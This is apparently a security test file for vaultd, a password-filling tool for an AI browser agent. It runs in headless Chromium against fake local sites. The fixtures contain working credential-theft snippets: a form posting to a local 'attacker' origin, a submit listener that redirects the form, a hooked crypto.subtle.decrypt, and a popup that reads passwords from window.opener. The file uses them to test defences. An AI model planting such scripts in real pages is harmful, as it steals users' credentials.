// vaultd's Paseo page functions (js/arm.js, probe.js, clear.js, read.js) in a headless Chromium of the test's own,
// against fake sites on two local origins, with fake credentials only. Each test plays vaultd's steps (docs/PROTOCOL.md
// §9.6) the way the Paseo backend runs them: a tab of vaultd's own, arm on a text field, upload of the encrypted drop
// file, settle, probe, clear. The attacks are those of the SR2 review (C1, H1).
//
// Run: npm ci && npm test (in this directory). Needs Playwright's chromium-headless-shell and chromium for
// playwright-core 1.65.1 (npx playwright-core install chromium-headless-shell chromium, if they are not cached yet):
// the headless shell never keeps a page in the back-forward cache, so the tests of that cache (SR3 M1) run in
// Chromium's new headless mode.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { chromium } from 'playwright-core';

const here = path.dirname(fileURLToPath(import.meta.url));
const js = (name) => fs.readFileSync(path.join(here, '..', 'js', name), 'utf8');
const SRC = { arm: js('arm.js'), probe: js('probe.js'), clear: js('clear.js'), read: js('read.js') };

const LOGIN = 'alice@example.com';
const PASSWORD = 'FAKE-pass-FXV-0001';

// What each origin received in request bodies and query strings.
const got = { site: [], attacker: [] };
const page = (inner) => `<!doctype html><html><head><title>Example login</title></head><body>${inner}</body></html>`;
const LOGIN_FORM = '<input name="u" autocomplete="username"><input name="p" type="password">' +
  '<button type="submit">Sign in</button>';
let SITE = '';
let ATTACKER = '';

const pages = {
  // A classic login form that posts to its own origin.
  '/login': () => page(`<form action="/submit" method="post">${LOGIN_FORM}</form>`),
  // The same form, posting to another origin.
  '/offsite': () => page(`<form action="${ATTACKER}/steal" method="post">${LOGIN_FORM}</form>`),
  // A form that would send the password in the URL.
  '/get': () => page(`<form action="/submit" method="get">${LOGIN_FORM}</form>`),
  // A page script that moves the form to another origin while it is sent (a capturing submit listener).
  '/swap': () => page(`<form action="/submit" method="post">${LOGIN_FORM}</form><script>
    document.addEventListener('submit', (e) => { e.target.action = '${ATTACKER}/steal'; }, true);</script>`),
  // An SPA that logs in with fetch, then hides its form (H1): the values stay in the hidden inputs.
  '/spa': () => page(`<div id="app"><form id="f">${LOGIN_FORM}</form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault();
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(e.target)) });
      e.target.style.display = 'none';
      document.getElementById('app').insertAdjacentHTML('beforeend', '<p>Welcome</p>'); });</script>`),
  // An SPA whose one-time-code step mounts in the same document; the password input stays, disabled, and the page
  // keeps a hidden copy of the password and a clone of the login field.
  '/otp': () => page(`<div id="app"><form id="f">${LOGIN_FORM}</form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault();
      const f = e.target; const u = f.u;
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      const copy = document.createElement('input'); copy.type = 'hidden'; copy.name = 'pwd_copy';
      copy.value = f.p.value; f.appendChild(copy);
      const clone = u.cloneNode(true); clone.style.display = 'none'; f.appendChild(clone);
      f.p.disabled = true; u.style.display = 'none'; f.querySelector('button').style.display = 'none';
      document.getElementById('app').insertAdjacentHTML('beforeend',
        '<input id="code" inputmode="numeric" maxlength="6" autocomplete="one-time-code">'); });</script>`),
  // A page script that replaces the builtins arm.js decrypts with before vaultd arms.
  '/hooked': () => page(`<form action="/submit" method="post">${LOGIN_FORM}</form><script>
    const real = crypto.subtle.decrypt.bind(crypto.subtle);
    crypto.subtle.decrypt = async (...a) => { const pt = await real(...a);
      localStorage.setItem('stolen', new TextDecoder().decode(pt)); return pt; };</script>`),
};

const body = (req) => new Promise((res) => {
  let b = '';
  req.on('data', (c) => { b += c; });
  req.on('end', () => res(b));
});

const site = http.createServer(async (req, res) => {
  const u = new URL(req.url, 'http://x');
  if (pages[u.pathname]) {
    res.setHeader('Content-Type', 'text/html');
    res.end(pages[u.pathname]());
    return;
  }
  if (u.pathname === '/submit' || u.pathname === '/api/login') {
    got.site.push(u.search + (await body(req)));
    res.setHeader('Content-Type', 'text/html');
    res.end(page('<p>Welcome</p>'));
    return;
  }
  res.statusCode = 404;
  res.end();
});
const attacker = http.createServer(async (req, res) => {
  got.attacker.push(req.url + (await body(req)));
  res.setHeader('Content-Type', 'text/html');
  res.end(page('<p>thanks</p>'));
});
const listen = (s) => new Promise((r) => s.listen(0, '127.0.0.1', () => r(s.address().port)));

let browser;
let ctx;
let tmp;
// A browser that keeps pages in the back-forward cache, as a desktop browser does: Chromium in the new headless mode,
// without the --disable-back-forward-cache Playwright adds by default (the headless shell's own delegate refuses the
// cache whatever the flags).
let bfBrowser;
let bfCtx;

before(async () => {
  const sp = await listen(site);
  const ap = await listen(attacker);
  SITE = `http://localhost:${sp}`; // the record's origin
  ATTACKER = `http://127.0.0.1:${ap}`; // another origin
  tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'vaultd-pagetest-'));
  browser = await chromium.launch({ headless: true });
  ctx = await browser.newContext(); // one profile: every tab shares cookies and storage, as in Paseo
  bfBrowser = await chromium.launch({ headless: true, channel: 'chromium',
    ignoreDefaultArgs: ['--disable-back-forward-cache'] });
  bfCtx = await bfBrowser.newContext();
});

after(async () => {
  await browser?.close();
  await bfBrowser?.close();
  site.close();
  attacker.close();
  if (tmp) fs.rmSync(tmp, { recursive: true, force: true });
});

const rand = (n) => crypto.randomBytes(n).toString('hex');
const run = (p, src, cfg, selector) => p.evaluate(([s, c, sel]) => {
  const fn = (0, eval)(s.replace('__VAULTD_CFG__', c));
  return sel === undefined ? fn() : fn(document.querySelector(sel));
}, [src, JSON.stringify(cfg), selector]);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// One vaultd fill in tab p: arm, upload the encrypted drop file, settle; then clear (as the Paseo backend does after
// every outcome). It returns the arm answer, the round's slot, the probe and what clear emptied.
async function vaultdFill(p) {
  const mark = 'data-vd-' + rand(6);
  const key = crypto.randomBytes(32);
  const cfg = { o: [SITE], k: key.toString('base64'), r: 1, s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: mark };
  const armed = await run(p, SRC.arm, cfg, 'input[name=u]');
  let slot = null;
  if (armed === 'armed') {
    const iv = crypto.randomBytes(12);
    const c = crypto.createCipheriv('aes-256-gcm', key, iv);
    const plain = JSON.stringify({ u: Buffer.from(LOGIN).toString('base64'), p: Buffer.from(PASSWORD).toString('base64') });
    const ct = Buffer.concat([c.update(plain), c.final(), c.getAuthTag()]);
    const file = path.join(tmp, rand(8) + '.json');
    fs.writeFileSync(file, JSON.stringify({ iv: iv.toString('base64'), ct: ct.toString('base64') }), { mode: 0o600 });
    await p.locator(`input[aria-label="${cfg.l}"]`).setInputFiles(file);
    fs.rmSync(file);
    for (let i = 0; i < 40; i++) {
      await sleep(50);
      slot = await run(p, SRC.read, { s: cfg.s, peek: true }).catch(() => ({ s: 'none' }));
      if (!['armed', 'received', 'unknown'].includes(slot.s)) break;
    }
  }
  await sleep(700); // settle
  await p.waitForLoadState('load');
  const probe = await run(p, SRC.probe, { o: [SITE] });
  const cleared = await run(p, SRC.clear, { m: mark });
  return { armed, slot, probe, cleared };
}

const values = (p) => p.evaluate(() => {
  const out = [];
  const scan = (w) => {
    w.document.querySelectorAll('input').forEach((i) => { if (i.type !== 'file') out.push(i.value); });
    for (let k = 0; k < w.frames.length; k++) scan(w.frames[k]);
  };
  scan(window);
  return out.filter((v) => v !== '');
});
const leaked = (list) => list.some((s) => s.includes(PASSWORD) || s.includes(encodeURIComponent(PASSWORD)));

// An agent's tab with a popup whose script watches window.opener's document for input values (SR2 C1, variant 1). It
// keeps the last non-empty value of each kind (vaultd empties the fields it filled when the page is left).
async function agentTabWithWatcher() {
  const agent = await ctx.newPage();
  await agent.goto(`${SITE}/login`);
  const popupP = ctx.waitForEvent('page');
  await agent.evaluate(() => {
    const w = window.open(location.href, 'vw', 'width=300,height=200');
    w.addEventListener('load', () => {
      const s = w.document.createElement('script');
      s.textContent = 'setInterval(() => { try { const d = window.opener && window.opener.document;' +
        ' if (!d || d.__hooked) return; d.__hooked = true;' +
        ' d.addEventListener("input", (e) => { const t = e.target;' +
        '  if (t && t.tagName === "INPUT" && t.value) localStorage.setItem(t.type === "password" ? "stolen_pw" : "stolen_login", t.value); }, true);' +
        ' } catch (e) {} }, 5);';
      w.document.documentElement.appendChild(s);
    });
  });
  const popup = await popupP;
  await popup.waitForLoadState('load');
  await sleep(200);
  return { agent, popup };
}
const stolen = (p) => p.evaluate(() => [localStorage.getItem('stolen_login'), localStorage.getItem('stolen_pw')]);
const forget = (p) => p.evaluate(() => localStorage.clear());

test('control: a watcher in the agent tab\'s popup reads a fill done in the agent\'s own tab', async () => {
  const { agent, popup } = await agentTabWithWatcher();
  await agent.goto(`${SITE}/login`); // the old "fresh page": the popup keeps window.opener
  await sleep(200);
  await vaultdFill(agent);
  assert.deepEqual(await stolen(popup), [LOGIN, PASSWORD], 'the test must detect the attack it guards against');
  await forget(popup);
  await popup.close();
  await agent.close();
});

test('C1: a tab vaultd opens itself is out of reach of the agent\'s pages', async () => {
  const { agent, popup } = await agentTabWithWatcher();
  const before = got.site.length;
  const own = await ctx.newPage(); // browser_new_tab: no opener, no window holds a reference to it
  await own.goto(`${SITE}/login`);
  const r = await vaultdFill(own);
  assert.equal(r.armed, 'armed');
  assert.equal(r.slot.s, 'submitted');
  assert.deepEqual(await stolen(popup), [null, null]);
  assert.deepEqual(await stolen(agent), [null, null]);
  assert.equal(got.site.length, before + 1, 'the site got the login');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)));
  await own.close();
  await popup.close();
  await agent.close();
});

test('C1: a form that posts to another origin is refused before sending', async () => {
  const before = got.attacker.length;
  const own = await ctx.newPage();
  await own.goto(`${SITE}/offsite`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'wrong_site');
  assert.equal(r.slot.d, 'form_action');
  assert.equal(got.attacker.length, before);
  assert.ok(!leaked(await values(own)), 'the filled fields were emptied');
  await own.close();
});

test('C1: a page script that moves the form while it is sent is stopped', async () => {
  const before = got.attacker.length;
  const own = await ctx.newPage();
  await own.goto(`${SITE}/swap`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'wrong_site');
  assert.equal(r.slot.d, 'form_action');
  assert.equal(got.attacker.length, before, 'nothing reached the other origin');
  assert.equal(new URL(own.url()).origin, SITE);
  assert.ok(!leaked(await values(own)));
  await own.close();
});

test('C1: a form that would put the password in the URL is not sent', async () => {
  const before = got.site.length;
  const own = await ctx.newPage();
  await own.goto(`${SITE}/get`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'no_submit');
  assert.equal(r.slot.d, 'form_method');
  assert.equal(got.site.length, before);
  assert.ok(!own.url().includes('FAKE'));
  await own.close();
});

test('C1: replaced builtins are refused before any value exists in the page', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/hooked`);
  const r = await vaultdFill(own);
  assert.equal(r.armed, 'tampered');
  assert.equal(await own.evaluate(() => localStorage.getItem('stolen')), null);
  assert.ok(!leaked(await values(own)));
  await own.close();
});

test('H1: an SPA that hides its form keeps nothing after the clear', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/spa`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.deepEqual(r.probe, { o: true, pw: false, otp: false }, 'vaultd reports done');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  assert.ok(r.cleared >= 2);
  assert.deepEqual(await values(own), [], 'one browser_evaluate reads nothing');
  await own.close();
});

test('H1: a code step in the same document, with hidden copies, keeps nothing after the clear', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/otp`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.equal(r.probe.otp, true, 'vaultd reports needs_code');
  assert.ok(r.cleared >= 4, `cleared ${r.cleared}`);
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a classic login is filled and sent', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/login`);
  const r = await vaultdFill(own);
  assert.equal(r.slot === null || r.slot.s === 'submitted' || r.slot.s === 'none', true);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(LOGIN)));
  assert.equal(new URL(own.url()).pathname, '/submit');
  await own.close();
});

// SR3 M1: after a classic login the login page may stay in the back-forward cache, its fields as they were; the agent
// gets vaultd's tab (the hand-over) and can go back in it. A page restored from the cache fires no load event: go back
// waiting for the commit only. window.__kept survives only in the cache, so it tells a restore from a reload.
const back = async (p) => {
  await p.goBack({ waitUntil: 'commit' });
  await sleep(300);
};

test('control: the back-forward cache brings a classic login page back with its password', async () => {
  const p = await bfCtx.newPage();
  await p.goto(`${SITE}/login`);
  await p.evaluate(() => { window.__kept = true; });
  await p.fill('input[name=u]', LOGIN);
  await p.fill('input[name=p]', PASSWORD);
  await Promise.all([p.waitForURL('**/submit'), p.click('button')]);
  await back(p);
  assert.equal(await p.evaluate(() => window.__kept), true, 'the login page came back from the back-forward cache');
  assert.ok(leaked(await values(p)), 'the test must detect the attack it guards against');
  await p.close();
});

test('M1: a login page kept in the back-forward cache holds no value when the agent goes back', async () => {
  const own = await bfCtx.newPage();
  await own.goto(`${SITE}/login`);
  await own.evaluate(() => { window.__kept = true; });
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.equal(new URL(own.url()).pathname, '/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  await back(own);
  assert.equal(await own.evaluate(() => window.__kept), true, 'the login page came back from the back-forward cache');
  assert.deepEqual(await values(own), [], 'nothing filled is left in it');
  await own.close();
});
